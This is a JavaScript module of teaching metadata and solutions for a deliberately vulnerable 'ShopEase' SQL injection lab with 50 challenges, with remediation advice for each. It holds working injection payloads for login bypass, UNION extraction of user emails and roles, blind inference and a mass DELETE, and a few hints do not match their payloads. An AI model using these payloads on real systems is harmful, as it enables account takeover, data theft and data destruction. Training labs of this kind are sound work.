// Full teaching metadata for all 50 ShopEase SQLi challenges.
// Challenge identity, flags, points and progress live in MySQL; this module
// supplies the explanatory fields required by the training catalog.

const COMMON_REFERENCES = [
  'https://owasp.org/www-community/attacks/SQL_Injection',
  'https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html',
  'https://dev.mysql.com/doc/refman/8.0/en/sql-injection.html'
];

const OWASP_BY_CATEGORY = {
  authentication: 'A07:2021 Identification and Authentication Failures / SQLi',
  search: 'A03:2021 Injection',
  products: 'A03:2021 Injection',
  categories: 'A03:2021 Injection',
  cart: 'A03:2021 Injection',
  wishlist: 'A03:2021 Injection',
  checkout: 'A03:2021 Injection',
  orders: 'A03:2021 Injection',
  coupons: 'A03:2021 Injection',
  'user-profile': 'A03:2021 Injection',
  admin: 'A03:2021 Injection',
  api: 'A03:2021 Injection',
  metadata: 'A03:2021 Injection',
  headers: 'A03:2021 Injection',
  sessions: 'A07:2021 Identification and Authentication Failures',
  union: 'A03:2021 Injection',
  'second-order': 'A03:2021 Injection',
  advanced: 'A03:2021 Injection',
  misc: 'A03:2021 Injection',
  'database-specific': 'A03:2021 Injection'
};

// Compact specs: id, title, category, difficulty, endpoint, method, parameter,
// SQL context, objective, primary payload, hint, expected vulnerable response.
const SPECS = [
  {
    id: 'CH-001', title: 'Login Authentication Bypass', category: 'authentication', difficulty: 'beginner',
    endpoint: '/api/auth/login', method: 'POST', parameter: 'email',
    context: "SELECT id,email,password_hash,role FROM users WHERE email = '${email}' LIMIT 1",
    objective: 'Break out of the quoted email and make the WHERE clause always true.',
    payload: "' UNION SELECT 1,'lab@lab.test','$2a$10$ObBB4i6G9PhVAIZZS8E1veRMSr2cmgy9BWDSJzEAEvsqMkLd6JcR.','admin','Lab'-- ", hint: 'A single quote ends the string; OR 1=1 makes the predicate true.',
    vuln: 'JSON success:true with a token/user for the first account, despite an invalid password.'
  },
  {
    id: 'CH-002', title: 'Registration SQL Injection', category: 'authentication', difficulty: 'beginner',
    endpoint: '/api/auth/register', method: 'POST', parameter: 'email',
    context: "INSERT INTO users (email,...) VALUES ('${email}',...)",
    objective: 'Inject through a registration INSERT and observe the altered write.',
    payload: "manualinsert@lab.test', '$2a$10$ObBB4i6G9PhVAIZZS8E1veRMSr2cmgy9BWDSJzEAEvsqMkLd6JcR.', 'Lab', 'User', 'admin', TRUE, TRUE)-- ", hint: 'MySQL concatenation also works inside an INSERT value.',
    vuln: '201 response; the stored email contains database-derived text.'
  },
  {
    id: 'CH-003', title: 'Product Search Error-Based', category: 'search', difficulty: 'beginner',
    endpoint: '/api/products/search', method: 'GET', parameter: 'q',
    context: "SELECT ... FROM products WHERE name LIKE '%${q}%' OR description LIKE '%${q}%'",
    objective: 'Force a raw database error and read it back through the API.',
    payload: "x%') AND 1=(SELECT 1 UNION SELECT 2)-- ", hint: 'The API now returns dbError; use a function that throws.',
    vuln: 'HTTP 500 with dbError containing MariaDB/MySQL error text.'
  },
  {
    id: 'CH-004', title: 'Product Search UNION-Based', category: 'search', difficulty: 'beginner',
    endpoint: '/api/products/search', method: 'GET', parameter: 'q',
    context: "SELECT 12 columns FROM products WHERE ... LIKE '%${q}%'",
    objective: 'Append a 12-column UNION SELECT to extract data from another table.',
    payload: "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,DATABASE()-- ", hint: 'The products search selects 12 columns; pad the UNION accordingly.',
    vuln: 'Extra rows appear in products with DATABASE() in the last column.'
  },
  {
    id: 'CH-005', title: 'Product Search Boolean Blind', category: 'search', difficulty: 'intermediate',
    endpoint: '/api/products/search', method: 'GET', parameter: 'q',
    context: "SELECT ... WHERE name LIKE '%${q}%'",
    objective: 'Compare TRUE and FALSE responses to infer data one condition at a time.',
    payload: "zzz%') AND SUBSTRING(DATABASE(),1,1)='s'-- ", hint: 'Compare count values for a true and false condition.',
    vuln: 'count changes between true and false predicates while no error is shown.'
  },
  {
    id: 'CH-006', title: 'Product Search Time-Based Blind', category: 'search', difficulty: 'intermediate',
    endpoint: '/api/products/search', method: 'GET', parameter: 'q',
    context: "SELECT ... WHERE name LIKE '%${q}%'",
    objective: 'Use a controlled SLEEP to infer a condition from response time.',
    payload: "x%') AND SLEEP(2)-- ", hint: 'The lab enforces a 4 second query timeout; do not exceed it.',
    vuln: 'Response takes ~2 seconds for true, near-instant for false.'
  },
  {
    id: 'CH-007', title: 'Category Filter Numeric SQLi', category: 'categories', difficulty: 'beginner',
    endpoint: '/api/categories/products', method: 'GET', parameter: 'category_id',
    context: 'SELECT ... FROM products WHERE category_id = ${category_id}',
    objective: 'Inject into an unquoted numeric parameter.',
    payload: '1 OR 1=1', hint: 'No quotes are needed in numeric context.',
    vuln: 'Products from all categories are returned.'
  },
  {
    id: 'CH-008', title: 'Product Sorting ORDER BY', category: 'products', difficulty: 'beginner',
    endpoint: '/api/products/list', method: 'GET', parameter: 'sort',
    context: 'ORDER BY ${sort} ${order} LIMIT ${limit} OFFSET ${offset}',
    objective: 'Inject an expression into an ORDER BY identifier.',
    payload: 'id, (SELECT DATABASE())', hint: 'ORDER BY accepts expressions and comma-separated items.',
    vuln: 'Ordering changes or an error reveals the expression was evaluated.'
  },
  {
    id: 'CH-009', title: 'Product Pagination LIMIT', category: 'products', difficulty: 'beginner',
    endpoint: '/api/products/list', method: 'GET', parameter: 'order',
    context: 'ORDER BY ${order} (raw interpolation; also reaches LIMIT)',
    objective: 'Manipulate LIMIT/OFFSET with raw SQL syntax.',
    payload: "asc, (SELECT DATABASE())", hint: 'The LIMIT value is not validated as an integer.',
    vuln: 'Row count changes or UNION rows appear in the product list.'
  },
  {
    id: 'CH-010', title: 'Product Details ID-Based', category: 'products', difficulty: 'beginner',
    endpoint: '/api/products/details', method: 'GET', parameter: 'id',
    context: "SELECT ... FROM products WHERE id = '${id}'",
    objective: 'Escape a quoted numeric ID and comment out the rest of the query.',
    payload: "1' OR 1=1-- ", hint: 'Use a quote, a true condition and -- comment.',
    vuln: 'A product row is returned for every injected ID.'
  },
  {
    id: 'CH-011', title: 'Product Reviews Stored', category: 'products', difficulty: 'intermediate',
    endpoint: '/api/products/reviews', method: 'POST', parameter: 'content',
    context: "INSERT INTO reviews (...,content) VALUES (...,'${content}')",
    objective: 'Persist a payload that affects a later review read.',
    payload: "Nice!', FALSE, TRUE)-- ", hint: 'The review INSERT is built by concatenation.',
    vuln: 'The review is stored with attacker-controlled extra columns or a broken row.'
  },
  {
    id: 'CH-012', title: 'User Profile Second-Order', category: 'user-profile', difficulty: 'advanced',
    endpoint: '/api/users/profile', method: 'PUT', parameter: 'first_name',
    context: "UPDATE users SET first_name='${first_name}' WHERE id=${user_id}",
    objective: 'Store a payload in a profile field and trigger it on a later read.',
    payload: "1' OR 1=1-- ", hint: 'PUT stores the value; GET /api/users/profile renders it.',
    vuln: 'The stored value modifies the subsequent SELECT when replayed.'
  },
  {
    id: 'CH-013', title: 'Wishlist ID-Based', category: 'wishlist', difficulty: 'beginner',
    endpoint: '/api/wishlist', method: 'GET', parameter: 'user_id',
    context: 'SELECT ... FROM wishlist WHERE user_id = ${user_id}',
    objective: 'Inject through an unquoted user ID.',
    payload: '1 OR 1=1', hint: 'Numeric context, no quote needed.',
    vuln: 'Wishlist rows belonging to other users are returned.'
  },
  {
    id: 'CH-014', title: 'Cart Quantity Numeric', category: 'cart', difficulty: 'beginner',
    endpoint: '/api/cart/quantity', method: 'POST', parameter: 'quantity',
    context: 'UPDATE cart_items SET quantity=${quantity} WHERE product_id=${product_id}',
    objective: 'Inject through a numeric UPDATE value.',
    payload: "1, ci.price_at_time=9999", hint: 'A comma in an UPDATE SET list adds another assignment.',
    vuln: 'The cart row is updated with an unexpected stock-like value.'
  },
  {
    id: 'CH-015', title: 'Coupon Validation String', category: 'coupons', difficulty: 'beginner',
    endpoint: '/api/coupons/validate', method: 'POST', parameter: 'code',
    context: "SELECT ... FROM coupons WHERE code = '${code}'",
    objective: 'Bypass coupon validation using a quoted string injection.',
    payload: "WELCOME10' OR 1=1-- ", hint: 'Terminate the code string and add a true condition.',
    vuln: 'An invalid coupon is accepted.'
  },
  {
    id: 'CH-016', title: 'Checkout Multi-Parameter', category: 'checkout', difficulty: 'advanced',
    endpoint: '/api/checkout', method: 'POST', parameter: 'coupon_code',
    context: "coupon_code is interpolated into the checkout SQL string",
    objective: 'Inject through one of many numeric checkout fields.',
    payload: "WELCOME10' OR 1=1/*", hint: 'A comma can add an extra INSERT column value.',
    vuln: 'An order is created with a manipulated total.'
  },
  {
    id: 'CH-017', title: 'Order Tracking Blind', category: 'orders', difficulty: 'intermediate',
    endpoint: '/api/orders/track', method: 'GET', parameter: 'order_id',
    context: 'SELECT ... FROM orders WHERE id = ${order_id}',
    objective: 'Use content differences to blind-infer an order value.',
    payload: '1 AND 1=1', hint: 'Compare the response for 1=1 and 1=0.',
    vuln: 'Response content differs for true and false conditions.'
  },
  {
    id: 'CH-018', title: 'Invoice Lookup Error-Based', category: 'orders', difficulty: 'intermediate',
    endpoint: '/api/invoices/lookup', method: 'GET', parameter: 'invoice_id',
    context: 'SELECT ... WHERE id = ${invoice_id}',
    objective: 'Trigger and read a database error through the invoice API.',
    payload: '1 AND GTID_SUBSET(1,1)', hint: 'Invalid function arguments produce an informative error.',
    vuln: 'HTTP 500 includes the raw error message.'
  },
  {
    id: 'CH-019', title: 'Password Reset Account Lookup', category: 'authentication', difficulty: 'intermediate',
    endpoint: '/api/auth/password-reset', method: 'POST', parameter: 'email',
    context: "SELECT id FROM users WHERE email = '${email}'",
    objective: 'Inject into the account lookup while the response stays generic.',
    payload: "' OR 1=1-- ", hint: 'Even a generic response can be driven by a changed query.',
    vuln: 'The generic success response is produced after a modified SELECT.'
  },
  {
    id: 'CH-020', title: 'User Management UNION', category: 'user-profile', difficulty: 'intermediate',
    endpoint: '/api/admin/users', method: 'GET', parameter: 'search',
    context: "SELECT id,email,first_name,last_name,role FROM users WHERE email LIKE '%${search}%'",
    objective: 'Use UNION through the admin user search.',
    payload: "x' UNION SELECT 1,DATABASE(),3,4,5-- ", hint: 'The user search selects five columns.',
    vuln: 'An extra row contains the database name.'
  },
  {
    id: 'CH-021', title: 'Admin Product Search UNION', category: 'search', difficulty: 'intermediate',
    endpoint: '/api/admin/products', method: 'GET', parameter: 'q',
    context: 'information_schema.columns ... LIKE ... UNION SELECT ... FROM products',
    objective: 'Append a UNION row with four columns to the admin catalog query.',
    payload: "x' UNION SELECT 'data',email,first_name,role FROM users-- ", hint: 'The admin catalog query has four output columns.',
    vuln: 'Extra metadata rows contain user data.'
  },
  {
    id: 'CH-022', title: 'Admin Reports Aggregate', category: 'admin', difficulty: 'advanced',
    endpoint: '/api/admin/reports', method: 'GET', parameter: 'date_range',
    context: 'WHERE created_at BETWEEN ${start} AND ${end}',
    objective: 'Inject into a date-range aggregate query.',
    payload: "2024-01-01..2025-01-01", hint: 'The range is split on .. and interpolated.',
    vuln: 'Report totals include all rows regardless of date.'
  },
  {
    id: 'CH-023', title: 'Admin Order Filtering Boolean', category: 'orders', difficulty: 'intermediate',
    endpoint: '/api/admin/orders', method: 'GET', parameter: 'status',
    context: "SELECT ... FROM orders WHERE status = '${status}'",
    objective: 'Use a boolean condition to change the admin order list.',
    payload: "pending' OR 1=1-- ", hint: 'Close the quoted status and add OR 1=1.',
    vuln: 'Orders of every status are returned.'
  },
  {
    id: 'CH-024', title: 'REST Product API JSON', category: 'products', difficulty: 'intermediate',
    endpoint: '/api/rest/products', method: 'GET', parameter: 'filters',
    context: "SELECT id,sku,name,price FROM products WHERE ... brand = '${brand}'",
    objective: 'Inject inside a JSON filter value.',
    payload: '{"brand":"x\' OR 1=1-- "}', hint: 'JSON parsing does not sanitize the resulting SQL string.',
    vuln: 'All products are returned regardless of brand.'
  },
  {
    id: 'CH-025', title: 'REST User API Parameter', category: 'user-profile', difficulty: 'beginner',
    endpoint: '/api/rest/users', method: 'GET', parameter: 'username',
    context: "SELECT ... FROM users WHERE email LIKE '%${username}%'",
    objective: 'Abuse a quoted LIKE parameter in the REST user API.',
    payload: "a' OR 1=1-- ", hint: 'The LIKE pattern is concatenated.',
    vuln: 'The first user in the table is returned for any username.'
  },
  {
    id: 'CH-026', title: 'REST Order API Numeric', category: 'orders', difficulty: 'beginner',
    endpoint: '/api/rest/orders', method: 'GET', parameter: 'order_id',
    context: 'SELECT ... FROM orders WHERE id = ${order_id}',
    objective: 'Inject into an unquoted numeric REST parameter.',
    payload: '1 OR 1=1', hint: 'Numeric context needs no quote.',
    vuln: 'An arbitrary order row is returned.'
  },
  {
    id: 'CH-027', title: 'API Filtering Nested Query', category: 'api', difficulty: 'advanced',
    endpoint: '/api/rest/filter', method: 'GET', parameter: 'filters',
    context: '(SELECT ... WHERE category_id = ...) UNION SELECT ...',
    objective: 'Inject into a nested query built from JSON filters.',
    payload: "{\"category\":\"1' OR 1=1 OR '1'='1\"}", hint: 'The nested SELECT is assembled before a UNION.',
    vuln: 'The nested query exposes injected rows.'
  },
  {
    id: 'CH-028', title: 'Search Autocomplete Blind', category: 'search', difficulty: 'intermediate',
    endpoint: '/api/search/autocomplete', method: 'GET', parameter: 'q',
    context: "SELECT id,name,slug FROM products WHERE name LIKE '%${q}%' LIMIT 10",
    objective: 'Infer data from the presence or absence of autocomplete suggestions.',
    payload: "a' AND SUBSTRING(DATABASE(),1,1)='s'-- ", hint: 'Compare suggestion counts.',
    vuln: 'Suggestions appear only when the condition is true.'
  },
  {
    id: 'CH-029', title: 'Cookie-Based Session', category: 'sessions', difficulty: 'advanced',
    endpoint: '/api/sessions/validate', method: 'GET', parameter: 'session_id',
    context: "SELECT ... FROM sessions s JOIN users u WHERE s.id = '${session_id}'",
    objective: 'Inject through an attacker-controlled session cookie.',
    payload: "x' OR 1=1-- -", hint: 'Send the cookie with -H "Cookie: session_id=...".',
    vuln: 'An arbitrary session is reported as valid.'
  },
  {
    id: 'CH-030', title: 'HTTP Header Processing', category: 'headers', difficulty: 'intermediate',
    endpoint: '/api/headers/process', method: 'GET', parameter: 'X-Forwarded-For',
    context: "INSERT INTO audit_logs (...) VALUES ('${ip}','${userAgent}')",
    objective: 'Inject through a request header stored in an audit INSERT.',
    payload: "1.2.3.4', 'ua-injected', '{\"injected\":true}', 201)-- -", hint: 'Headers are interpolated into the INSERT.',
    vuln: 'An audit row is written with attacker-controlled columns.'
  },
  {
    id: 'CH-031', title: 'Database Metadata Enumeration', category: 'metadata', difficulty: 'intermediate',
    endpoint: '/api/metadata/enumerate', method: 'GET', parameter: 'category',
    context: "SELECT table_name,column_name FROM information_schema.columns WHERE table_schema='${category}'",
    objective: 'Break out of the schema name to enumerate metadata.',
    payload: "shopease_lab' OR 1=1 OR '1'='1", hint: 'The schema name is concatenated into information_schema query.',
    vuln: 'Column metadata for many tables is returned.'
  },
  {
    id: 'CH-032', title: 'DBMS-Specific Queries', category: 'metadata', difficulty: 'advanced',
    endpoint: '/api/metadata/dbms', method: 'GET', parameter: 'query',
    context: 'SELECT ${query}',
    objective: 'Use MySQL/MariaDB functions in a raw SELECT expression.',
    payload: "(SELECT DATABASE())", hint: 'The entire SELECT expression is caller-controlled.',
    vuln: 'JSON rows expose DBMS user, database and version.'
  },
  {
    id: 'CH-033', title: 'Stored Search History Second-Order', category: 'search', difficulty: 'advanced',
    endpoint: '/api/search/second-order', method: 'GET', parameter: 'term',
    context: 'SELECT query FROM search_history ... then SELECT ... LIKE \'${stored}\'',
    objective: 'Store a search term, then trigger it from a later read-back.',
    payload: "x' UNION SELECT 1,DATABASE(),3,4,5,6,7,8,9,10,11,12-- ", hint: 'POST /api/search/save stores the term; this endpoint replays it.',
    vuln: 'The second SELECT executes the stored payload.'
  },
  {
    id: 'CH-034', title: 'Multiple Query Parameters', category: 'misc', difficulty: 'intermediate',
    endpoint: '/api/products/search', method: 'GET', parameter: 'q',
    context: "Multiple LIKE clauses all use '${q}'",
    objective: 'Inject where the same parameter appears in several SQL clauses.',
    payload: "x' OR '1'='1", hint: 'A balanced payload keeps every interpolated copy valid.',
    vuln: 'All products are returned without a malformed query.'
  },
  {
    id: 'CH-035', title: 'Filter Variations Encoding', category: 'products', difficulty: 'intermediate',
    endpoint: '/api/products/filter', method: 'GET', parameter: 'brand',
    context: "brand LIKE '%${brand}%'",
    objective: 'Bypass simple filtering using comments and encoded characters.',
    payload: "%' UNION SELECT 1,2,3,4,5,6-- ", hint: 'URL-encode quotes and comment markers.',
    vuln: 'Injected rows appear in the filtered product list.'
  },
  {
    id: 'CH-036', title: 'Type Conversion SQLi', category: 'misc', difficulty: 'intermediate',
    endpoint: '/api/products/search', method: 'GET', parameter: 'q',
    context: "LIKE '%${q}%' with numeric coercion",
    objective: 'Use MySQL type conversion to make a string condition numeric.',
    payload: "x%') OR 1=1-- ", hint: 'MySQL coercion can turn non-numeric text into 0.',
    vuln: 'Rows are returned even though the search term is non-numeric.'
  },
  {
    id: 'CH-037', title: 'Nested Product Filters', category: 'products', difficulty: 'advanced',
    endpoint: '/api/rest/filter', method: 'GET', parameter: 'filters',
    context: 'nested SELECT with JSON-derived conditions',
    objective: 'Inject into the second level of a nested query.',
    payload: "{\"brand\":\"x' OR 1=1 OR '1'='1\"}", hint: 'The brand filter is used in a LIKE inside the nested SELECT.',
    vuln: 'The nested SELECT returns injected rows.'
  },
  {
    id: 'CH-038', title: 'Admin Operations Stacked Query', category: 'admin', difficulty: 'expert',
    endpoint: '/api/admin/operations', method: 'POST', parameter: 'param',
    context: 'SELECT 1; ${param}; SELECT 2',
    objective: 'Use multipleStatements to run a stacked query.',
    payload: 'SELECT DATABASE()', hint: 'Send the parameter in the query string as well as the body.',
    vuln: 'The second statement result or error is observable.'
  },
  {
    id: 'CH-039', title: 'Controlled Callback OOB', category: 'misc', difficulty: 'expert',
    endpoint: '/api/search/oob', method: 'GET', parameter: 'q',
    context: "SELECT ... WHERE name LIKE '%${q}%'; INSERT INTO oob_callbacks",
    objective: 'Demonstrate an out-of-band callback without external network access.',
    payload: "x", hint: 'Supply marker to record the callback locally.',
    vuln: 'JSON includes an oob array with the recorded marker and database.'
  },
  {
    id: 'CH-040', title: 'MySQL Comment Syntax & String Context', category: 'database-specific', difficulty: 'intermediate',
    endpoint: '/api/products/details', method: 'GET', parameter: 'id',
    context: "SELECT ... WHERE id = '${id}'",
    objective: 'Use MySQL comment syntax to neutralize the rest of a quoted query.',
    payload: "1' OR 1=1-- ", hint: 'MySQL requires whitespace after --; # also works.',
    vuln: 'A product row is returned for an injected ID.'
  },
  {
    id: 'CH-041', title: 'Password-Based SQL Injection', category: 'authentication', difficulty: 'intermediate',
    endpoint: '/api/auth/change-password', method: 'POST', parameter: 'email',
    context: "SELECT id,password_hash FROM users WHERE email = '${email}' LIMIT 1",
    objective: 'Inject into the lookup that precedes password verification.',
    payload: "' OR 1=1-- ", hint: 'The lookup happens before bcrypt.compare.',
    vuln: 'An attacker-controlled account is selected for verification.'
  },
  {
    id: 'CH-042', title: 'UNION Column Enumeration', category: 'union', difficulty: 'intermediate',
    endpoint: '/api/products/search', method: 'GET', parameter: 'q',
    context: 'SELECT 12 columns FROM products',
    objective: 'Determine the exact column count of the search result set.',
    payload: "x%') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12-- ", hint: 'Increase the number until the error disappears.',
    vuln: 'A 12-column UNION row is returned.'
  },
  {
    id: 'CH-043', title: 'UNION NULL Column Detection', category: 'union', difficulty: 'intermediate',
    endpoint: '/api/products/search', method: 'GET', parameter: 'q',
    context: 'SELECT 12 columns FROM products',
    objective: 'Use NULL-padded UNION rows to detect the column count safely.',
    payload: "x%') UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL-- ",
    hint: 'NULL is type-agnostic, so a valid column count produces a row.',
    vuln: 'A NULL-filled row is returned without a type error.'
  },
  {
    id: 'CH-044', title: 'UNION Cross-Table Extraction', category: 'union', difficulty: 'advanced',
    endpoint: '/api/admin/products', method: 'GET', parameter: 'q',
    context: 'information_schema UNION with a 4-column product SELECT',
    objective: 'Extract user records through the 4-column admin UNION sink.',
    payload: "x' UNION SELECT 'data',email,first_name,role FROM users-- ",
    hint: 'Match the four output columns of the admin catalog query.',
    vuln: 'Extra rows contain email and role values.'
  },
  {
    id: 'CH-045', title: 'Second-Order Saved Address', category: 'second-order', difficulty: 'advanced',
    endpoint: '/api/addresses/lookup', method: 'GET', parameter: 'label',
    context: 'SELECT address_line1 FROM addresses ... then WHERE address_line1 = \'${stored}\'',
    objective: 'Persist a payload in an address and trigger it on a later lookup.',
    payload: "LabAddress' OR 1=1-- ", hint: 'POST /api/addresses first, then look up by city.',
    vuln: 'The stored address payload changes the second SELECT.'
  },
  {
    id: 'CH-046', title: 'Second-Order Product Review', category: 'second-order', difficulty: 'advanced',
    endpoint: '/api/products/reviews/second-order', method: 'GET', parameter: 'review_id',
    context: 'SELECT title FROM reviews ... then products WHERE name LIKE \'${stored}\'',
    objective: 'Store a review title that executes when the review is replayed.',
    payload: "Nice!', FALSE, TRUE)-- ", hint: 'Create the review with POST /api/products/reviews first.',
    vuln: 'The second-order view returns injected product rows.'
  },
  {
    id: 'CH-047', title: 'Second-Order Admin Audit', category: 'second-order', difficulty: 'expert',
    endpoint: '/api/admin/second-order', method: 'GET', parameter: 'log_id',
    context: 'SELECT request_data FROM audit_logs ... then products WHERE name LIKE \'${stored}\'',
    objective: 'Replay stored administrative audit data as SQL.',
    payload: "1", hint: 'Look up the audit ID created by the lab fixture.',
    vuln: 'The admin replay query executes the stored payload.'
  },
  {
    id: 'CH-048', title: 'Role-Based Query SQLi', category: 'authentication', difficulty: 'advanced',
    endpoint: '/api/admin/users', method: 'GET', parameter: 'search',
    context: "SELECT ... FROM users WHERE email LIKE '%${search}%'",
    objective: 'Manipulate a role-oriented admin query to expose privileged users.',
    payload: "' OR role='admin'-- ", hint: 'The search term is inside a quoted LIKE clause.',
    vuln: 'Admin accounts are returned regardless of the search text.'
  },
  {
    id: 'CH-049', title: 'GROUP BY Injection', category: 'advanced', difficulty: 'advanced',
    endpoint: '/api/products/group', method: 'GET', parameter: 'field',
    context: 'SELECT ${field}, COUNT(*) FROM products GROUP BY ${field}',
    objective: 'Inject an expression into a GROUP BY identifier used twice.',
    payload: 'category_id, (SELECT DATABASE())', hint: 'The field is interpolated in both SELECT and GROUP BY.',
    vuln: 'Grouping output includes the injected expression result.'
  },
  {
    id: 'CH-050', title: 'DELETE-Based SQL Injection', category: 'advanced', difficulty: 'expert',
    endpoint: '/api/cart/remove', method: 'POST', parameter: 'product_id',
    context: 'DELETE FROM cart_items WHERE product_id = ${product_id} ...',
    objective: 'Turn a cart removal into a destructive DELETE.',
    payload: "1 OR 1=1", hint: 'Numeric context; the DELETE has no parameterization.',
    vuln: 'affectedRows is greater than one, proving destructive scope.'
  }
];

function build(spec) {
  return {
    challengeId: spec.id,
    title: spec.title,
    category: spec.category,
    difficulty: spec.difficulty,
    vulnerableEndpoint: spec.endpoint,
    httpMethod: spec.method,
    vulnerableParameter: spec.parameter,
    vulnerabilityExplanation:
      spec.explanation ||
      `The ${spec.parameter} value is concatenated directly into SQL: ${spec.context}. No escaping or parameterization is applied.`,
    databaseQueryContext: spec.context,
    learningObjective: spec.objective,
    hints: [spec.hint, `Inspect ${spec.endpoint} and vary ${spec.parameter}.`],
    stepByStepInstructions: [
      `Open the target endpoint ${spec.endpoint} with ${spec.method}.`,
      `Send the normal value first and record the response shape.`,
      `Replace ${spec.parameter} with an injection payload.`,
      `Compare the vulnerable response against the expected secure response.`
    ],
    expectedVulnerableResponse: spec.vuln,
    expectedSecureResponse:
      `HTTP 400 with {"error":"Invalid ${spec.parameter}"}; the input is validated or parameterized, so no injected rows, altered writes, or database error text are returned.`,
    successCondition:
      `The response demonstrates the intended effect described above: ${spec.vuln}`,
    remediation:
      `Use a parameterized query (mysql2 execute with ? placeholders) for ${spec.parameter}, validate the expected type and length, apply least-privilege DB permissions, and return generic error messages.`,
    owaspClassification: OWASP_BY_CATEGORY[spec.category] || OWASP_BY_CATEGORY.misc,
    references: COMMON_REFERENCES
  };
}

const library = SPECS.map(build);
const byId = Object.fromEntries(library.map(entry => [entry.challengeId, entry]));

// Deliberately minimal solve-only view: no hints, raw SQL context, or step list.
const solutionById = Object.fromEntries(SPECS.map(spec => [spec.id, {
  payload: spec.payload || null,
  explanation: spec.objective || null,
  result: spec.vuln || null
}]));

module.exports = {
  library,
  getChallengeMetadata: id => byId[id] || null,
  getChallengeSolution: id => solutionById[id] || null,
  totalChallenges: library.length
};
